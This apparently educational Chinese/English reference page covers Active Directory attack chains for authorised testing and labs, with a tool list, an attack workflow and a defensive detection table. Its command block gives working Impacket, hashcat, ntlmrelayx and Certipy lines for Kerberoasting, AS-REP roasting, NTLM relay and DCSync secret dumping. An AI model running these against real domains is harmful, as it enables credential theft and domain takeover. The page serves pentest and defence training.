# Active Directory 攻擊 / AD Attack Paths

> **僅限授權滲透測試、CTF/攻防賽與自建實驗室。** 對未授權的網域進行這些動作在台灣違反《刑法》妨害電腦使用罪。見 [`../DISCLAIMER.md`](../DISCLAIMER.md)。紅隊總覽見 [`README.md`](README.md)。

Active Directory（AD，微軟的網域帳號與權限系統，企業內網的核心）是 OSCP、PNPT 與多數台灣企業型攻防賽（Hack the Tainan、HITCON Cyber Range）的主戰場。典型攻擊鏈：**列舉 → Kerberoast → 離線破解 → 橫向 → DCSync → Domain Admin**。

## 常見弱點 / Common weaknesses

| 弱點 | 說明 | 利用方向 |
|---|---|---|
| Kerberoasting | 服務帳號 SPN 的票據可離線爆破 | GetUserSPNs → hashcat `-m 13100` |
| AS-REP Roasting | 關閉預先驗證的帳號可索取可爆破票據 | GetNPUsers → hashcat `-m 18200` |
| NTLM relay / coercion | 強制機器驗證並中繼到其他服務 | ntlmrelayx + Coercer/PetitPotam |
| Pass-the-Hash / PtR | 有 NTLM hash 即可認證，不需明文 | NetExec / Impacket |
| ADCS 錯誤設定（ESC1–ESC16） | 憑證範本可被濫用取得網域權限 | Certipy |
| 弱 ACL / 委派 | 錯誤授權形成提權路徑 | BloodHound 找路徑 |

## 工具 / Tools

| 工具 | 用途 | 連結 |
|---|---|---|
| **BloodHound CE** | 以圖分析 AD 攻擊路徑（v8，OpenGraph） | [github](https://github.com/SpecterOps/BloodHound) |
| **SharpHound** | BloodHound 的 C# 蒐集器 | [github](https://github.com/SpecterOps/SharpHound) |
| **BloodHound.py** | Python 蒐集器（免落地 Windows） | [github](https://github.com/dirkjanm/BloodHound.py) |
| **Rubeus** | Kerberos 操作（Kerberoast/AS-REP/票據） | [github](https://github.com/GhostPack/Rubeus) |
| **Impacket** | `GetUserSPNs.py`/`GetNPUsers.py`/`secretsdump.py`(DCSync) | [github](https://github.com/fortra/impacket) |
| **Certipy** | ADCS 列舉與 ESC 濫用 | [github](https://github.com/ly4k/Certipy) |
| **Responder** | LLMNR/NBT-NS/mDNS 毒化、憑證擷取 | [github](https://github.com/lgandx/Responder) |
| **Coercer / PetitPotam** | 強制機器驗證（配合 relay） | [Coercer](https://github.com/p0dalirius/Coercer) · [PetitPotam](https://github.com/topotam/PetitPotam) |
| **Kerbrute** | 使用者列舉 / AS-REP | [github](https://github.com/ropnop/kerbrute) |
| **NetExec (nxc)** | SMB/LDAP/MSSQL/WinRM 列舉與執行（CrackMapExec 後繼） | [github](https://github.com/Pennyw0rth/NetExec) |

> ⚠️ 舊的 `BloodHoundAD/BloodHound` 為 Legacy v4、已停止維護；一律改用 SpecterOps 的 CE 與 SharpHound。

## 攻擊流程 SOP / Workflow

```
1. 蒐集：SharpHound / BloodHound.py 匯出圖資
2. 分析：BloodHound 找最短路徑到 Domain Admin（Shortest Paths、Owned 標記）
3. Roast：GetUserSPNs.py / GetNPUsers.py 取票 → hashcat 離線破解
4. 橫向：Responder+ntlmrelayx 中繼，或以 NetExec 做 PtH / 執行
5. 取網域祕密：secretsdump.py 做 DCSync 匯出 krbtgt / 全網 hash
6. ADCS：Certipy find 列舉範本 → ESC1 等濫用取得高權憑證
7. 持續化（授權範圍內）：黃金/白銀票據（概念與偵測見下）
```

常用指令（實驗室靶域）：

```bash
# Kerberoast
impacket-GetUserSPNs -request -dc-ip 10.10.10.10 CORP.LOCAL/user:Password
hashcat -m 13100 spns.hash /usr/share/wordlists/rockyou.txt

# AS-REP roast
impacket-GetNPUsers CORP.LOCAL/ -usersfile users.txt -dc-ip 10.10.10.10

# DCSync（需具備複寫權限）
impacket-secretsdump -just-dc CORP.LOCAL/admin@10.10.10.10

# NTLM relay（擷取 Responder 關閉 SMB/HTTP 後中繼）
impacket-ntlmrelayx -tf targets.txt -smb2support

# ADCS 列舉
certipy find -u user@corp.local -p Password -dc-ip 10.10.10.10 -vulnerable
```

## 實驗室走查 / Lab walkthrough

- **GOAD（Game of Active Directory）**——刻意做錯設定的多網域 AD 靶場，最適合練整條鏈：[github](https://github.com/Orange-Cyberdefense/GOAD)。
- 建好後流程：`nxc smb <range>` 盤點主機 → `BloodHound.py -c all` 蒐集 → BloodHound 標記 Owned、跑 Shortest Paths → 照上面 SOP 逐步走到 krbtgt。
- 其他：HackTheBox Pro Labs（Dante/Zephyr）、TryHackMe「Attacktive Directory」。

## 偵測 / 防禦對應（藍隊視角）

| 攻擊 | 偵測訊號 | 強化 |
|---|---|---|
| Kerberoast | 4769（RC4 票據、異常數量）| AES-only、強隨機服務密碼、gMSA |
| AS-REP roast | 4768（無預先驗證）| 關閉 DONT_REQUIRE_PREAUTH |
| DCSync | 4662（複寫權限被非 DC 使用）| 限制複寫 ACL |
| NTLM relay | SMB signing 缺失、異常驗證來源 | 強制 SMB/LDAP signing、EPA、關閉 NTLM |

Honey SPN / honey 帳號可當低誤報的早期警報。偵測工程做法見 [`../blue-team/threat-hunting.md`](../blue-team/threat-hunting.md)。

## 深入 / Go deeper

- [The Hacker Recipes — Active Directory](https://www.thehacker.recipes/)
- [HackTricks — Windows / AD](https://book.hacktricks.xyz/windows-hardening/active-directory-methodology)
- [SpecterOps BloodHound 文件](https://bloodhound.specterops.io/)
